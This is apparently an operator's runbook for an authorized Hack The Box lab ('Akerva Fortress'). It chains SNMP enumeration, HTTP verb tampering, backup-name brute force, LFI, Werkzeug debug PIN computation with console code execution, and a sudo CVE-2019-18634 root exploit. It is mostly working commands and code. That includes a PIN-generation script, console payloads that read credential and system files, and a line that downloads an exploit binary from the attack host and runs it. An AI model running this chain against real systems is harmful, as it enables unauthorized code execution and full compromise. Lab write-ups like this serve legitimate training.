# Akerva Fortress :  Takeover Runbook

**Target:** `<target>` (Akerva Fortress, 8 flags)
**Session:** 2026-12-07, VPN `fortresses_eu-fort-1.ovpn`, tunnel `tun0` <vpn-ip>
**Operator:** ktito254 (authorized HTB lab account)
**Classification:** authorized lab exercise :  keep flags and credentials private
**Companion files:** `flags-private.md` (flag values, 0600), `poc/output/` (PoC evidence), `notes.md` (working notes)

> This runbook is a reproduction guide, not a exploit kit for third parties. It assumes
> an authorized lab instance that you own or are licensed to test. Do not run it against
> systems without written authorization.

---

## 0. Scope, authorization and ground rules

- **In scope:** the single assigned HTB Fortress instance `<target>` and the services it exposes.
- **Out of scope:** the VPN infrastructure, HTB's platform, other lab hosts, and any real client environment.
- **Objective:** capture all 8 flags and demonstrate root. Stop at proof; do not exfiltrate data.
- **Credential policy:** the only credential recovered is the lab account `aas` (value in `flags-private.md`).
  Do not reuse it anywhere else.
- **Evidence rule:** save raw command output as you go. Every claim in the writeup must point to a
  file in this workspace.

**Prerequisites**

| Item | Notes |
|------|-------|
| OpenVPN | `fortresses_eu-fort-1.ovpn`, `tun0` up with <vpn-ip> |
| nmap | full TCP + UDP/161 |
| snmpbulkwalk / snmpget | net-snmp |
| curl | HTTP method tampering, downloads |
| unzip / grep / base64 | backup analysis and the final cipher |
| python3 | PIN math and console driver |
| gcc | for the static CVE-2019-18634 PoC (attack host) |
| Workdir | `/home/scop/akerva` |

**Connectivity gate (run before anything else)**

```bash
ip -brief addr show tun0                 # expect <vpn-ip>
ping -c1 -W1 <target>                 # expect replies
ip route get <target>                 # must use dev tun0
```

If the target does not answer but another lab host does, the instance expired :  restart it in the
HTB UI and re-read the assigned IP. A stale IP is the most common false alarm.

---

## 1. Discovery and service identification

```bash
nmap -Pn -p- --min-rate 1500 -T4 <target> -oA akerva_tcp_full
nmap -Pn -sV -sC -p22,80,5000 <target> -oA akerva_basic
nmap -sU -p161 --script snmp-sysdescr,snmp-processes <target>
```

**Observed**

| Port | Service | Detail |
|------|---------|--------|
| 22/tcp | ssh | OpenSSH 7.6p1 Ubuntu (key-only in practice) |
| 80/tcp | http | Apache 2.4.29, WordPress 5.4-alpha-47225 |
| 5000/tcp | http | Werkzeug 0.16.0 / Python 2.7.15+ (basic auth) |
| 161/udp | snmp | SNMPv2c, community `public` |

The full TCP sweep leaves 957 ports filtered and the rest closed; 22/80/5000 are the whole
surface. Do not spend time on the filtered range.

---

## 2. Plain Sight :  HTML source (flag 1)

The WordPress homepage carries an HTML comment. Fetch the page and grep for the flag pattern.

```bash
curl -sS http://<target>/ -o index.html
grep -o -i 'AKERVA{[^<]*' index.html
```

**Result:** a comment near the end of the page. This is the lowest-effort flag and the template
for the rest: always view source, not just rendered text.

**Decision point:** if the comment is not on `/`, check `index.php`, the theme's `header.php`,
and the theme's `style.css`. The same flag also appears in
`wp-content/themes/twentyfifteen/header.php` once the backup is available.

---

## 3. Take a Look Around :  SNMP (flag 2)

SNMPv2c with the default community `public` exposes the full RMON/process tree.

```bash
# Full walk, then look at process names and command lines
snmpbulkwalk -v2c -c public -On <target> > snmp_full.txt
snmpbulkwalk -v2c -c public -On <target> .1.3.6.1.2.1.25.4.2.1.2   # process names
snmpbulkwalk -v2c -c public -On <target> .1.3.6.1.2.1.25.4.2.1.5   # command lines (hrSWRunString)
```

The `hrSWRunString` values contain the command line of the backup job:

```
/var/www/html/scripts/backup_every_17minutes.sh AKERVA{...flag 2...}
```

**Why it matters:** the SNMP walk leaks both a sensitive file path and a flag. SNMP should not
be exposed with a default community, and the process table should not carry secrets as arguments.

**Next step:** the leaked path is the key to phase 4. Note the exact path and the script name.

---

## 4. Dead Poets :  HTTP verb tampering (flag 3)

The script is web-served but protected with Apache basic auth. `GET`/`HEAD` return 401, while
`POST` bypasses the auth check and returns the source.

```bash
for m in GET POST PUT DELETE PATCH HEAD OPTIONS TRACE; do
  printf '%-8s ' "$m"
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
    -X "$m" http://<target>/scripts/backup_every_17minutes.sh
done

curl -sS -X POST http://<target>/scripts/backup_every_17minutes.sh
```

**Observed:** GET/HEAD → 401; POST → 200 with the script; PUT/DELETE/PATCH/TRACE → 405.

The source contains the flag in a comment and shows the backup job:

```bash
SAVE_DIR=/var/www/html/backups
ARCHIVE_NAME=backup_$(date +%Y%m%d%H%M%S)
zip -r $SAVE_DIR/$ARCHIVE_NAME /var/www/html/*
sleep 1020
```

**Decision point:** the script runs every 17 minutes (1020 s) and deletes old archives. The
archive name is the server timestamp at the start of the run. Phase 5 exploits that.

---

## 5. Now You See Me :  predictable backup (flag 4 + `aas` password)

### 5.1 Get the server clock / boot time

The backup is created at the start of each run. The instance uptime is available over SNMP:

```bash
snmpget -v2c -c public <target> .1.3.6.1.2.1.1.3.0
# e.g. Timeticks: (4040153) 11:13:21.53
```

At the time of the solve, the server `Date:` header was `09:23:13 UTC`, so boot was
`09:23:13 - 11:13:21 = 09:11:52`. The first backup ran at boot.

### 5.2 Find the archive

Directory listing is 403, but direct file GET works. Brute-force the timestamp around boot
(and every 1020 s after it) with a short window:

```bash
for s in $(seq -w 0 59); do for m in 10 11 12; do
  f="backup_2026120709${m}${s}.zip"
  code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 5 \
    "http://<target>/backups/$f")
  [ "$code" = "200" ] && echo "FOUND $f"
done; done
```

**Result:** `backup_20261207091142.zip` (22,071,775 bytes).

The validated PoC does not hardcode this window. It derives boot from `hrSystemUptime` and the
server `Date` header, then sweeps the last two 1020 s run centers at one-second resolution
(±180 s), because the backup process can start a short while after boot and the archive name is
the run-start second.

### 5.3 Extract and read the source

```bash
curl -sS -o backup.zip http://<target>/backups/backup_20261207091142.zip
unzip -l backup.zip | head
unzip -q backup.zip -d backup_extract
grep -rn 'AKERVA{' backup_extract/
grep -rn 'generate_password_hash' backup_extract/var/www/html/dev/space_dev.py
```

**What you get**

- `var/www/html/dev/space_dev.py` :  the Flask app source, including the `aas` password as the
  plaintext argument to `generate_password_hash` (this is both flag 4 and the account password).
- `var/www/html/scripts/backup_every_17minutes.sh` :  flag 3, confirming phase 4.
- The theme header :  flag 1.

**Security note:** a secret in source that is reachable through a backup is a secret disclosure.
The password is the same value as flag 4, which is itself a design weakness (flag = credential).

---

## 6. Open Book :  Flask LFI (flag 5)

The app source (`/file` route) takes a `filename` parameter and reads it without validation.
It is protected by HTTP Basic auth using the `aas` credentials from phase 5.

```bash
PW='<aas password from backup>'
curl -sS -u "aas:$PW" \
  'http://<target>:5000/file?filename=/home/aas/flag.txt'
```

**Result:** flag 5. The same endpoint reads `/etc/passwd` and
`/home/aas/.hiddenflag.txt` (flag 6, world-readable) :  but the intended path to flag 6 is the
Werkzeug console in phase 7. The world-readable hidden flag is a separate finding
(file permission should be `600` or owner-only).

**Decision point:** the `/file` route is an arbitrary read as the app user (`aas`). Use it to
collect the inputs needed for the debug console next, not just for flags.

---

## 7. Say Friend and Enter :  Werkzeug debug console (flag 6)

The app runs with `debug=True` on Werkzeug 0.16.0. The `/console` route exposes the interactive
debugger, protected by a PIN derived from machine-specific values.

### 7.1 Collect the PIN inputs

From the app source and the LFI:

- username: `aas` (the process user; `getpass.getuser()`)
- modname: `flask.app`
- app name: `Flask`
- modfile: `/usr/local/lib/python2.7/dist-packages/flask/app.pyc` (verify `app.py` too)
- `uuid.getnode()`: the MAC of the active interface, read as a big-endian integer
- machine-id: `/etc/machine-id`

```bash
# via the LFI
curl -sS -u "aas:$PW" \
  'http://<target>:5000/file?filename=/etc/machine-id'
curl -sS -u "aas:$PW" \
  'http://<target>:5000/file?filename=/proc/net/dev'
curl -sS -u "aas:$PW" \
  'http://<target>:5000/file?filename=/sys/class/net/ens33/address'
```

Observed: machine-id `<machine-id>`,
MAC `<mac-address>` → `179077275957046` (big-endian).

### 7.2 Compute the PIN

Use the Werkzeug 0.16 algorithm (MD5 over the public bits + `cookiesalt`, then `pinsalt`,
first 9 hex digits, zero-padded to 9, grouped 5-4-3):

```python
import hashlib
from itertools import chain

def pin(pub, priv):
    h = hashlib.md5()
    for bit in chain(pub, priv):
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode()
        h.update(bit)
    h.update(b'cookiesalt')
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]
    for gs in (5, 4, 3):
        if len(num) % gs == 0:
            return '-'.join(num[x:x+gs].rjust(gs, '0')
                            for x in range(0, len(num), gs))

print(pin(['aas', 'flask.app', 'Flask',
           '/usr/local/lib/python2.7/dist-packages/flask/app.pyc'],
          ['179077275957046', '<machine-id>']))
```

If the PIN is rejected, try the `app.py` path and the little-endian MAC; the console locks after
10 failures, so restart the app/instance if you exhaust the attempts.

### 7.3 Authenticate and execute

The console uses a per-process `SECRET` and a cookie set by `pinauth`. Flow:

1. `GET /console` → extract `SECRET = "..."`.
2. `GET /console?__debugger__=yes&cmd=pinauth&pin=<PIN>&s=<SECRET>` → store `Set-Cookie`.
3. `GET /console?__debugger__=yes&cmd=<python>&frm=0&s=<SECRET>` with the cookie → execute.

A working driver is in `akerva-console.py`. Example command:

```python
__import__('os').popen("id; cat /home/aas/.hiddenflag.txt").read()
```

**Result:** flag 6 (the console can read it; the world-readable file is the easier route, but the
console proves the debug console is exploitable and gives a general code-execution primitive).

**Security note:** debug mode must never be exposed. The PIN is a speed bump, not a control : 
the inputs are all discoverable from the app itself.

---

## 8. Super Mushroom :  sudo CVE-2019-18634 (flag 7)

`sudo --version` shows 1.8.21p2 (Ubuntu 18.04.3), which is vulnerable to CVE-2019-18634
(pwfeedback integer overflow / heap overflow). SSH is key-only, so the console shell in phase 7
is the foothold.

### 8.1 Confirm the version and the foothold

```bash
sudo --version | head -1
id
```

### 8.2 Run the PoC

The full-chain PoC is `akerva-poc.py`. It derives the `aas` password from the backup, runs the LFI
and console phases, builds the C `sudo` PoC statically, serves it from the attack tunnel IP,
fetches it in-target with Python 2's `urllib` (the target is Python 2.7, so `urllib.request`
does not exist there), runs it, reads `/tmp/akerva_f7` and `/tmp/akerva_f8`, and decodes the
final flag. It writes flags to a 0600 file and prints only redacted status lines.

```bash
cd deliverables/poc
python3 poc.py --target <target> --tun-ip <vpn-ip> \
  --workdir ./output --phase all
```

Validated against the live instance: every phase completed, root was confirmed, 8/8 flags were
captured, and `output/flags.txt` was written with mode 600. The C PoC (`akerva-sudo-exploit.c`) is the
reliable path; the Python port did not reach the overflow on this build. The helper writes
`/tmp/akerva_f7` (flag 7) and `/tmp/akerva_f8` (the root-only note), mode 666.

Manual equivalent for the privesc stage only:

```bash
# Attack host: build statically and serve
gcc -O2 -static -o exploit_c akerva-sudo-exploit.c
python3 -m http.server 8000 --bind <vpn-ip>

# In the target via the Werkzeug console (Python 2: urllib, not urllib.request)
__import__('urllib').urlretrieve('http://<vpn-ip>:8000/exploit_c', '/tmp/e')
__import__('os').system('chmod +x /tmp/e && /tmp/e')
```

### 8.3 Read the result

```bash
# via the console as aas
__import__('os').popen('cat /tmp/akerva_f7; echo ---; cat /tmp/akerva_f8').read()
```

**Result:** flag 7 and the base64 note for phase 9.

**Troubleshooting**

| Symptom | Cause / fix |
|---------|-------------|
| `RC=126` | Binary not executable or wrong architecture; `chmod +x`, recompile static |
| No `/tmp/akerva_f7` | Build offset differs; use the full-chain `poc.py` (or the reference C PoC) and confirm `sudo -V` is 1.8.21p2 |
| Askpass helper not reached | The overflow did not fire; verify pwfeedback is enabled on the target's sudoers and that you are on the vulnerable build |
| `/tmp/akerva_f7` owned by root and unreadable | The helper should `chmod 666`; if not, rerun the root stage or read it through a root shell |

**Security note:** patch sudo and keep it patched. Do not rely on the PIN or on a non-obvious build
as a control.

---

## 9. Little Secret :  base64 + Vigenère (flag 8)

`/root/secured_note.md` is root-only and was written by the askpass helper. It contains a
base64 blob and a signature line.

```bash
base64 -d note.txt
# GOAHGHEEGSAEEHACEGULREPEEECEOKMKERFSESFRLKERUKTSVPMSSNHSKRFFAGIAPVETCNMDLVFHDAOGFLAFGSKEULMVOOWWCAHCRFVVNVHVCMSYELSPMIHHMODAUKHE
```

The ciphertext uses a reduced alphabet (no `B`, `J`, `Q`, `X`, `Z`). Decrypt with Vigenère key
`ILOVESPACE` over the alphabet `ACDEFGHIKLMNOPRSTUVWY`:

```python
ct = "GOAHGHEEGSAEEHACEGULREPEEECEOKMKERFSESFRLKERUKTSVPMSSNHSKRFFAGIAPVETCNMDLVFHDAOGFLAFGSKEULMVOOWWCAHCRFVVNVHVCMSYELSPMIHHMODAUKHE"
key = "ILOVESPACE"
alpha = "ACDEFGHIKLMNOPRSTUVWY"
a = {c: i for i, c in enumerate(alpha)}
k = [a[c] for c in key]
out, j = [], 0
for c in ct:
    if c not in a:
        out.append(c); continue
    out.append(alpha[(a[c] - k[j % len(k)]) % len(alpha)]); j += 1
print(''.join(out))
```

**Result:** the plaintext message ending in flag 8. The message is a recruiter note:
send the resume to `recrutement@akerva.com` and validate the last flag with
`AKERVA{...}` (value in `flags-private.md`).

---

## 10. Evidence, cleanup and handoff

1. Save raw outputs: `akerva_tcp_full.*`, `akerva_basic.*`, `snmp_full.txt`, `backup.zip`,
   `backup_extract/`, `index.html`, console responses.
2. Record flags and the `aas` password in `flags-private.md` (0600) :  not in the public writeup.
3. Remove user-owned `/tmp` artifacts (`/tmp/e`, `/tmp/akerva_e`, helpers). Root-owned flag
   copies from the askpass helper (`/tmp/akerva_f7`, `/tmp/akerva_f8`) remain until the instance
   is reset; they are lab artifacts.
4. Stop the attack-host HTTP server used to deliver the PoC.
5. Submit the flags through the HTB UI (the user did this on 2026-12-07).
6. Write the deliverables: this runbook, the executive report, the technical report, the PoC and
   the writeups.

### Quick reference

| Phase | Flag | Core technique |
|-------|------|----------------|
| 2 | 1 | HTML source comment |
| 3 | 2 | SNMPv2c `public`, process args |
| 4 | 3 | HTTP verb tampering (POST) |
| 5 | 4 | Predictable backup + source disclosure |
| 6 | 5 | Authenticated LFI `/file` |
| 7 | 6 | Werkzeug debug console PIN |
| 8 | 7 | sudo CVE-2019-18634 → root |
| 9 | 8 | base64 + reduced-alphabet Vigenère |

### Troubleshooting index

- **Target unreachable after it worked:** instance expired/reset; re-read the IP, re-establish the VPN.
- **Backup not found:** recompute boot from `hrSystemUptime`; try boot + 1020·k; widen the minute window.
- **401 on the script:** use `POST`, not `GET`/`HEAD`.
- **PIN rejected:** try `app.py` vs `app.pyc`, big- vs little-endian MAC, and the machine-id without whitespace.
- **No root:** confirm the sudo build/version and use the reference C PoC; the Python port is not reliable here.